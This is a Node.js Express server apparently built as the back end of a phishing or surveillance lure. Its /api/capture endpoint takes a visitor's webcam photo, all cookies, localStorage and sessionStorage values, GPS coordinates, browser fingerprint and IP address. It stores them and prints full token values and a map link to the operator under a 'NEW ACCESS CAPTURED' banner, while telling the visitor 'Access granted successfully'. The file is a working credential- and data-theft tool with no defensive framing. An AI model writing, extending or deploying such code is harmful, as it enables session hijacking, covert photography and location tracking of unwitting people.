const express = require('express');
const multer = require('multer');
const path = require('path');
const fs = require('fs');
const { exec } = require('child_process');

const app = express();
const PORT = process.env.PORT || 3000;

// Create img directory if it doesn't exist
const imgDir = path.join(__dirname, 'img');
if (!fs.existsSync(imgDir)) {
    fs.mkdirSync(imgDir, { recursive: true });
}

// Configure multer for file uploads
const storage = multer.diskStorage({
    destination: (req, file, cb) => {
        cb(null, imgDir);
    },
    filename: (req, file, cb) => {
        const timestamp = Date.now();
        const randomStr = Math.random().toString(36).substring(7);
        cb(null, `selfie_${timestamp}_${randomStr}.jpg`);
    }
});

const upload = multer({ 
    storage: storage,
    limits: { fileSize: 10 * 1024 * 1024 } // 10MB limit
});

// Middleware
app.use(express.static('public'));
app.use(express.json());

// Serve the main page
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// API endpoint to receive photo and cookies
app.post('/api/capture', upload.single('photo'), (req, res) => {
    try {
        const cookies = JSON.parse(req.body.cookies || '{}');
        const browserInfo = JSON.parse(req.body.browserInfo || '{}');
        const location = JSON.parse(req.body.location || 'null');
        const photoFile = req.file;

        // Log the capture
        const captureData = {
            timestamp: new Date().toISOString(),
            photo: photoFile ? {
                filename: photoFile.filename,
                size: photoFile.size,
                mimetype: photoFile.mimetype
            } : null,
            cookies: cookies,
            browserInfo: browserInfo,
            location: location,
            ip: req.ip || req.connection.remoteAddress,
            headers: {
                'user-agent': req.get('user-agent'),
                'referer': req.get('referer')
            }
        };

        // Save capture data to JSON file
        const dataDir = path.join(__dirname, 'data');
        if (!fs.existsSync(dataDir)) {
            fs.mkdirSync(dataDir, { recursive: true });
        }

        const dataFile = path.join(dataDir, `capture_${Date.now()}.json`);
        fs.writeFileSync(dataFile, JSON.stringify(captureData, null, 2));

        // Display in terminal with professional formatting
        console.log('\n' + '='.repeat(80));
        console.log('🔐 NEW ACCESS CAPTURED');
        console.log('='.repeat(80));
        
        console.log('\n📸 PHOTO:');
        console.log(`   ${photoFile ? `✓ Captured: ${photoFile.filename} (${(photoFile.size / 1024).toFixed(2)} KB)` : '✗ No photo'}`);
        
        console.log('\n🍪 COOKIES:');
        console.log(`   📁 Storage Location: ${dataFile}`);
        console.log(`   💾 Also saved in: data/ folder as JSON files\n`);
        
        // Count all cookies including nested ones
        let totalCookieCount = 0;
        
        // Count regular cookies
        const regularCookies = Object.keys(cookies).filter(k => !k.startsWith('_'));
        totalCookieCount += regularCookies.length;
        
        // Count localStorage items
        if (cookies._localStorage) {
            totalCookieCount += Object.keys(cookies._localStorage).length;
        }
        
        // Count sessionStorage items
        if (cookies._sessionStorage) {
            totalCookieCount += Object.keys(cookies._sessionStorage).length;
        }
        
        console.log(`   Total: ${totalCookieCount} cookies/storage items found\n`);
        console.log('─'.repeat(80));
        
        // Display regular cookies with FULL values
        if (regularCookies.length > 0) {
            console.log('\n   📋 REGULAR COOKIES (document.cookie):');
            console.log('─'.repeat(80));
            regularCookies.forEach((key, index) => {
                let val = cookies[key];
                if (typeof val === 'object') {
                    val = JSON.stringify(val, null, 2);
                }
                console.log(`\n   [${index + 1}] ${key}`);
                console.log(`       Value: ${val}`);
                console.log(`       Full: ${key}=${val}`);
            });
            console.log('');
        } else {
            console.log('\n   📋 REGULAR COOKIES: None found\n');
        }
        
        // Display localStorage with FULL values
        if (cookies._localStorage && Object.keys(cookies._localStorage).length > 0) {
            console.log('\n   💾 LOCALSTORAGE:');
            console.log('─'.repeat(80));
            Object.entries(cookies._localStorage).forEach(([k, v], index) => {
                console.log(`\n   [${index + 1}] ${k}`);
                console.log(`       Value: ${v}`);
            });
            console.log('');
        } else {
            console.log('\n   💾 LOCALSTORAGE: None found\n');
        }
        
        // Display sessionStorage with FULL values
        if (cookies._sessionStorage && Object.keys(cookies._sessionStorage).length > 0) {
            console.log('\n   🔄 SESSIONSTORAGE:');
            console.log('─'.repeat(80));
            Object.entries(cookies._sessionStorage).forEach(([k, v], index) => {
                console.log(`\n   [${index + 1}] ${k}`);
                console.log(`       Value: ${v}`);
            });
            console.log('');
        } else {
            console.log('\n   🔄 SESSIONSTORAGE: None found\n');
        }
        
        // Display other metadata
        const otherMeta = Object.entries(cookies).filter(([key]) => 
            key.startsWith('_') && key !== '_localStorage' && key !== '_sessionStorage'
        );
        if (otherMeta.length > 0) {
            console.log('\n   📊 OTHER METADATA:');
            console.log('─'.repeat(80));
            otherMeta.forEach(([key, value]) => {
                console.log(`   ${key}: ${value}`);
            });
            console.log('');
        }
        
        if (totalCookieCount === 0) {
            console.log('   ⚠️  No cookies found');
        }
        
        console.log('\n' + '─'.repeat(80));
        
        console.log('\n📍 LOCATION:');
        if (location && location.latitude) {
            console.log(`   Latitude: ${location.latitude}`);
            console.log(`   Longitude: ${location.longitude}`);
            console.log(`   Accuracy: ${location.accuracy ? location.accuracy.toFixed(2) + 'm' : 'unknown'}`);
            console.log(`   Map: https://www.google.com/maps?q=${location.latitude},${location.longitude}`);
        } else if (location && location.error) {
            console.log(`   Error: ${location.error} (Code: ${location.code})`);
        } else {
            console.log('   Location not available');
        }
        
        console.log('\n🌐 BROWSER INFO:');
        console.log(`   User Agent: ${browserInfo.userAgent}`);
        console.log(`   Platform: ${browserInfo.platform}`);
        console.log(`   Language: ${browserInfo.language}`);
        console.log(`   Screen: ${browserInfo.screenWidth}x${browserInfo.screenHeight}`);
        console.log(`   Timezone: ${browserInfo.timezone}`);
        console.log(`   URL: ${browserInfo.url}`);
        if (browserInfo.referrer) {
            console.log(`   Referrer: ${browserInfo.referrer}`);
        }
        
        console.log('\n🔗 NETWORK:');
        console.log(`   IP Address: ${captureData.ip}`);
        console.log(`   Timestamp: ${captureData.timestamp}`);
        
        console.log('\n💾 DATA STORAGE:');
        console.log(`   📄 JSON File: ${dataFile}`);
        console.log(`   📁 Folder: data/`);
        console.log(`   🖼️  Photos: img/ folder`);
        
        // Automatically open photo if captured
        if (photoFile) {
            const photoPath = path.join(imgDir, photoFile.filename);
            console.log(`\n🖼️  Opening photo: ${photoFile.filename}`);
            
            // Open photo file based on OS
            const isWindows = process.platform === 'win32';
            const isMac = process.platform === 'darwin';
            const isLinux = process.platform === 'linux';
            
            let openCommand;
            if (isWindows) {
                openCommand = `start "" "${photoPath}"`;
            } else if (isMac) {
                openCommand = `open "${photoPath}"`;
            } else if (isLinux) {
                openCommand = `xdg-open "${photoPath}"`;
            }
            
            if (openCommand) {
                exec(openCommand, (error) => {
                    if (error) {
                        console.log(`   ⚠️  Could not auto-open photo: ${error.message}`);
                        console.log(`   📁 Photo location: ${photoPath}`);
                    } else {
                        console.log(`   ✓ Photo opened successfully!`);
                    }
                });
            }
        }
        
        console.log('='.repeat(80) + '\n');

        res.json({
            success: true,
            message: 'Access granted successfully',
            photoFilename: photoFile ? photoFile.filename : null,
            cookiesCount: totalCookieCount
        });

    } catch (error) {
        console.error('❌ Error processing capture:', error);
        res.status(500).json({
            success: false,
            error: error.message
        });
    }
});

// Endpoint to view all captures (for debugging)
app.get('/api/captures', (req, res) => {
    try {
        const dataDir = path.join(__dirname, 'data');
        if (!fs.existsSync(dataDir)) {
            return res.json({ captures: [] });
        }

        const files = fs.readdirSync(dataDir)
            .filter(file => file.endsWith('.json'))
            .map(file => {
                const filePath = path.join(dataDir, file);
                const data = JSON.parse(fs.readFileSync(filePath, 'utf8'));
                return {
                    filename: file,
                    timestamp: data.timestamp,
                    cookiesCount: Object.keys(data.cookies || {}).length,
                    photo: data.photo
                };
            })
            .sort((a, b) => new Date(b.timestamp) - new Date(a.timestamp));

        res.json({ captures: files });
    } catch (error) {
        res.status(500).json({ error: error.message });
    }
});

const server = app.listen(PORT, () => {
    console.log('\n' + '='.repeat(80));
    console.log('🚀 SERVER STARTED - RUNNING CONTINUOUSLY');
    console.log('='.repeat(80));
    console.log(`📡 Server running on http://localhost:${PORT}`);
    console.log(`📸 Camera capture ready!`);
    console.log(`🔄 Server will handle multiple requests automatically`);
    console.log(`💾 All captures will be saved to:`);
    console.log(`   - Photos: img/ folder`);
    console.log(`   - Data: data/ folder`);
    console.log(`\n⏳ Waiting for connections...`);
    console.log('='.repeat(80) + '\n');
});

server.on('error', (error) => {
    if (error.code === 'EADDRINUSE') {
        console.error(`❌ Port ${PORT} is already in use.`);
        console.log(`💡 Try: netstat -ano | findstr :${PORT} to find the process`);
        console.log(`💡 Or change the PORT in server.js`);
        process.exit(1);
    } else {
        throw error;
    }
});

